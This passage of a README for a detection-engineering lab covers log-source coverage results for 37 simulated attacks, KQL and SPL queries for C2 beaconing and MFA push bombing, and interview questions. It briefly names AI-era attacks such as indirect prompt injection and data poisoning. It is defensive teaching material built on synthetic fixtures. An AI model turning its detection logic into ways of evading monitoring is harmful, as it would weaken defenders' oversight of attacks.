  without EDR           lose  9: ClickFix, Web shell, LOLBin abuse, Ransomware, Lateral movement, Fileless malware, Infostealer token replay, Wiper, Malicious AI agent
  without Email         lose  3: Spearphishing, Quishing (QR phishing), AI-generated phishing
  without NDR/flow      lose  3: C2 beaconing, Network scanning, SYN flood
  without MLOps         lose  2: Data poisoning, Model theft
  without WAF           lose  2: SQL injection, DDoS
  without Agent logs    lose  1: Indirect prompt injection
  without API gw        lose  1: API token abuse
  without CI            lose  1: Supply-chain attack
  without Cloud audit   lose  1: Cloud misconfiguration
  without DB audit      lose  1: Insider threat
  without DLP           lose  1: Data exfiltration; weaker: Insider threat
  without DNS           lose  1: DNS tunnelling
  without Edge appl.    lose  1: Edge exploitation
  without Inference     lose  1: Adversarial AI input
  without Payments      lose  1: Deepfake impersonation
  without Calls         lose  0: weaker: Deepfake impersonation
  without Help desk     lose  0: weaker: Vishing

== 7. 'If you only had IdP + EDR logs' ==
  detected 17/37 (all sources: 37/37)
    kept    Password spraying
    kept    Credential stuffing
    kept    MFA push bombing
    kept    Session hijacking
    kept    OAuth consent abuse
    kept    ClickFix
    kept    Web shell
    kept    LOLBin abuse
    kept    Ransomware
    kept    Lateral movement
    kept    Vishing (degraded: severity medium, no call record)
    kept    Account takeover
    kept    Fileless malware
    kept    Device code phishing
    kept    Infostealer token replay
    kept    Wiper
    kept    Malicious AI agent
    MISSED  DNS tunnelling              needs DNS
    MISSED  C2 beaconing                needs NDR/flow
    MISSED  SQL injection               needs WAF
    MISSED  API token abuse             needs API gw
    MISSED  Data exfiltration           needs DLP
    MISSED  Cloud misconfiguration      needs Cloud audit
    MISSED  Edge exploitation           needs Edge appl.
    MISSED  DDoS                        needs WAF
    MISSED  Spearphishing               needs Email
    MISSED  Supply-chain attack         needs CI
    MISSED  Indirect prompt injection   needs Agent logs
    MISSED  Insider threat              needs DB audit
    MISSED  Network scanning            needs NDR/flow
    MISSED  SYN flood                   needs NDR/flow
    MISSED  Quishing (QR phishing)      needs Email
    MISSED  AI-generated phishing       needs Email
    MISSED  Deepfake impersonation      needs Payments
    MISSED  Data poisoning              needs MLOps
    MISSED  Model theft                 needs MLOps
    MISSED  Adversarial AI input        needs Inference
  Note: a real EDR also records DNS queries and network connections (Sysmon 22/3, DeviceNetworkEvents),
  so in real life IdP + EDR partly covers DNS tunnelling, beaconing, scanning and floods. This lab keeps those
  in their own sources. The AI-era rules mostly need NEW sources (MLOps, inference, payments): plan for them.
```

How to read it:

- **Section 2:** 37/37 detected, 45 alerts: 42 true positives, 2 cross-scenario hits and **1 false positive** (the same `it.ops2` alert as before: the 14 new rules added none on their tricky-benign data). Precision is 100% for every rule except lateral movement (50%). The first 23 rows are unchanged from the original lab except session hijacking, which now also sees the infostealer's replay. Some attacks give more than one alert (two web shells on two servers, two LOLBins, three cloud changes). In a real SIEM you would group them into one incident.
- **Sections 6 and 7:** the IdP is worth 10 detections and EDR 9, email and NDR 3 each, and every other source 1 or 2. Most of those 1-detection sources still matter, though, because they cover the attacks that hurt most (edge devices, supply chain, insider). Coverage is not only a count.
- **Degraded, not lost:** without help-desk data, vishing is still caught from the IdP chain (reset → new device → new ASN) but only as **medium**. Without DLP, the insider alert drops from critical to high. Without the IdP, the infostealer is still caught on the endpoint, as high instead of critical. Without call records, the deepfake payment is still caught in the payment audit, as high instead of critical.
- **The note under section 7** matters in interviews: in real life EDR also sees DNS and network connections, so IdP + EDR covers a bit more than this lab shows. The lab keeps sources separate on purpose, so each dependency is easy to see.

## Run it in your SIEM (hedged)

The rules translate directly to KQL and SPL. The [cheat sheet](../../03-attacks-and-detection-signals.md) has a sketch for most rows, and the [KQL and SPL cheat sheet](../../../cybersecurity-track/06-siem-sentinel-splunk/05-kql-spl-cheat-sheet.md) has the everyday queries. Table and field names below are the common ones; **adapt them to your tables and verify** with `| take 5` / `| head 5`.

```kusto
// C2 beaconing: coefficient of variation of connection gaps (Defender XDR / Sentinel)
DeviceNetworkEvents
| where Timestamp > ago(1d) and RemoteIPType == "Public"
| sort by DeviceName asc, RemoteIP asc, RemotePort asc, Timestamp asc
| extend Gap = iff(DeviceName == prev(DeviceName) and RemoteIP == prev(RemoteIP) and RemotePort == prev(RemotePort),
                   datetime_diff("second", Timestamp, prev(Timestamp)), long(null))
| where isnotnull(Gap)
| summarize N = count(), MeanGap = avg(Gap), SdGap = stdev(Gap) by DeviceName, RemoteIP, RemotePort
| where N >= 20 and MeanGap between (10 .. 3600)
| extend CV = SdGap / MeanGap
| where CV <= 0.1
```

Splunk (SPL), MFA push bombing on Okta (event names: verify in your System Log):

```text
index=okta eventType IN ("user.mfa.okta_verify.deny_push","user.authentication.auth_via_mfa")
| eval denied=if(eventType=="user.mfa.okta_verify.deny_push",1,0)
| stats sum(denied) as denies max(eval(if(denied=0,_time,null()))) as approved_at by actor.alternateId
| where denies>=5 AND isnotnull(approved_at)
```

Then do what this lab does, in the SIEM:

1. **Replay a true positive.** Run the attack safely in a **test tenant or lab VM you own** (for example Atomic Red Team tests for ClickFix-like PowerShell or LOLBins on a throwaway VM), and confirm the rule fires.
2. **Run it on 30 days of real data** before you enable it, and count false positives. Tune with allow-lists and baselines, not by raising thresholds until it goes quiet.
3. **Write the false-positive notes and the first triage step** into the rule (Sigma `falsepositives:`, Sentinel analytics rule description), as in the [Sigma-style rules](../../../cybersecurity-track/06-siem-sentinel-splunk/lab/rules/password_spray.yml) of the SIEM lab.
4. **Map coverage** with ATT&CK IDs (verify them at attack.mitre.org) and keep a "which source feeds which rule" table, as section 5 of the demo does.

## Files

| File | What it does |
|---|---|
| `make_fixtures.py` | Deterministic generator for the 18 JSONL files and `ground_truth.json` (seed 20261103; the Dec 2026 generators run after the original ones with their own seeds, so the original 23 scenarios did not change) |
| `detectors.py` | `CONFIG`, 37 rules (`RULES`), helpers (`shannon_entropy`, `coefficient_of_variation`, `base_domain`, `levenshtein`, `lookalike_of`, `agent_command_allowed`), `run_all`, `classify`, `scorecard`, `suppressed` |
| `demo.py` | Scorecard, evidence, noise, coverage, "drop one source", "IdP + EDR only" |
| `test_cs_detection_signals.py` | 99 tests: fixtures are fake and deterministic, no rule cites an ATT&CK ID revoked in v19, 37/37 detected, exactly 1 known false positive, 2 known cross-scenario hits, entropy, CV and edit-distance maths, beacon, DNS, scan and SYN-flood rules on hand-made data, one "what makes it fire" test per new rule, removing a source removes exactly its dependent detections, optional sources only change severity |

## What you learned

- Every infographic row is a **query over a specific table**. If you never onboard the table, the attack is invisible, whatever your SIEM costs.
- **Behaviour beats indicators:** the rules key on parent-child pairs, rates, baselines and sequences, not on the attacker's IPs (which change).
- **Sequences** (click → sign-in, call → reset → new device, exploit → new admin, read external → off-plan tool) are stronger than single events, and they are why the SIEM sits in the "where to check" column.
- **Tricky benign data is the real test.** Office NAT bursts, mobile IP changes, nightly expdp jobs and antivirus DNS lookups are what break naive rules.
- **Baselines per entity** (per user, per token, per DBA) beat global thresholds.
- **AI-era attacks are caught by behaviour and process, not by "is this AI?"** A look-alike domain plus a payment-change intent, an executive request with no callback, a hash that differs from the manifest, an API key asking for full scores 600 times an hour: none of these needs a deepfake or AI-text detector.
- **New attack, new table.** Data poisoning, model theft and adversarial probing are invisible until the ML pipeline, model registry and inference gateway send logs to the SOC.

## Interview questions

<details><summary><b>Q1. Your manager can fund two more log sources. How do you decide which?</b></summary>
Build a coverage map: for each attack or ATT&CK technique you care about, which source shows it. Then rank sources by what they add over what you already have, weighted by impact and cost. In this lab, IdP and EDR together cover 17 of 37 attacks. The next sources depend on the business: internet-facing apps → WAF; cloud-heavy → cloud audit (cheap); VPN appliances → edge syslog (no EDR on them); crown-jewel databases → DB audit + DLP; models in production → MLOps and inference logs. I would show the "drop one source" table and the gaps by name, not only a count.
</details>

<details><summary><b>Q2. How does your DNS-tunnelling rule avoid alerting on every CDN?</b></summary>
It needs three things together, per base domain: volume (many unique subdomains), length (long labels) and randomness (Shannon entropy around 3.5 bits/char or more). CDNs have long names, but few unique ones per client. Antivirus hash lookups match all three, so they go on an explicit, reviewed allow-list, and the lab prints what the allow-list hides. In production I would add record type (TXT/NULL), bytes per domain and domain age, and use the Public Suffix List for the base domain.
</details>

<details><summary><b>Q3. Explain the coefficient of variation in beacon detection, and its limits.</b></summary>
Take the gaps between a host's connections to one destination. CV is their standard deviation divided by their mean, so it does not depend on the period. A 60-second beacon with ±3 s jitter gives about 0.03, and human traffic gives about 1. The limits: C2 frameworks add 20 to 50% jitter or sleep for hours, legitimate agents are perfectly periodic (allow-list them), and NAT can merge hosts. Combine CV with payload-size regularity, destination rarity and age, and JA3/JA4, and look over long windows.
</details>

<details><summary><b>Q4. Your lateral-movement rule fires on a new IT admin. Do you raise the threshold?</b></summary>
Not first. The alert is technically correct (new admin paths), and the missing context is that the person is new. Enrich with HR joiner data, change tickets and asset ownership, and suppress known onboarding for a short window. Raising the threshold from 2 to 3 new hosts removed the false positive here and still caught the attack, but only because this attacker touched three hosts. Any threshold change should be tested against true-positive samples, and the trade-off written down.
</details>

<details><summary><b>Q5. How would you detect AI-generated phishing if you cannot tell AI text from human text?</b></summary>
I would not try to. Detect what the message wants and where it comes from: a sender domain that is a near-miss of a real vendor (edit distance 1 or 2), registered days ago, and an intent to change bank details or move money urgently. In the lab the AI-text score is present on every message and ignored, and flipping all the scores changes nothing. Then add the process control that the attacker cannot write around: every bank-detail change is confirmed by calling the vendor on a number already on file.
</details>

<details><summary><b>Q6. Your data-science team asks what the SOC needs to detect model theft and poisoning. What do you ask them for?</b></summary>
Three log feeds: the model registry and artifact storage audit (who downloaded which weights, from where, how many bytes), the training pipeline audit (dataset source, manifest hash vs computed hash, which job used which dataset version, review status), and the inference or AI-gateway log per API key (volume, input diversity, whether full scores or logprobs were requested, confidence). With those, the rules are ordinary SOC rules: a baseline per identity, a hash comparison, a rate per key. Without them, all three AI-era rows in this lab are invisible.
</details>

---

Only test systems you own or have written permission to test.
